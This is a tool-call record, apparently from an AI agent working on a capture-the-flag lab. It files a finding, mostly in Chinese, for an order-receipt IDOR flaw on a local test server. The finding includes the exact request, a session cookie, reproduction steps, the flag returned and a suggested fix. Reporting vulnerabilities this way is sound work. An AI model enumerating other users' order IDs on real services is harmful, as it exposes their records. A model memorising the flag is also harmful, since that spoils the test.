# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"GET /order/300401/receipt（Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw0buQ.44BwnIj9EWKwvYFSNidjPyGIOtE）-\u003e HTTP/1.1 200 OK，响应 code 节点为 flag{85c0d827-5e28-4577-be2b-319bdcbf872d}；本人 /orders 不含 300401。","parameter":"orderId（URL path /order/\u003cid\u003e/receipt）","payload":"GET /order/300401/receipt（订单 300401 非本人所有）","reproduction":"1. 用 test:test 正常登录获取 session cookie；2. GET /orders 确认本人订单 ID；3. 请求不在本人订单列表中的 /order/300401/receipt；4. 响应 200 并返回他人订单收据内容含 flag。","request":"GET /order/300401/receipt HTTP/1.1\r\nHost: 127.0.0.1:32768\r\nCookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw0buQ.44BwnIj9EWKwvYFSNidjPyGIOtE\r\n\r\n","response":"HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\n\r\n\u003cp\u003e\u003cstrong\u003eOrder ID:\u003c/strong\u003e 300401\u003c/p\u003e\u003ccode class=\"text-white\"\u003e\u0026#34;flag{85c0d827-5e28-4577-be2b-319bdcbf872d}\u0026#34;\u003c/code\u003e","severity":"high","solution":"在 /order/\u003cid\u003e/receipt 处理逻辑中校验订单归属当前登录用户，越权时返回 403/404；订单 ID 建议改用不可枚举的随机标识。","summary":"登录用户可通过 GET /order/\u003cid\u003e/receipt 读取任意订单的收据，服务端不校验订单与当前用户的归属关系。以 test 账号（user_id=10032，本人订单为 300123/300214/300327/300481）请求他人订单 300401，返回 200 且响应包含 flag{85c0d827-5e28-4577-be2b-319bdcbf872d}，可遍历订单 ID 窃取全部用户交易记录。","target":"http://127.0.0.1:32768/order/300401/receipt","title":"订单收据水平越权 (IDOR) / Order Receipt IDOR","type":"unauth-access"},"identifier":"risk_idor_flag"}
```

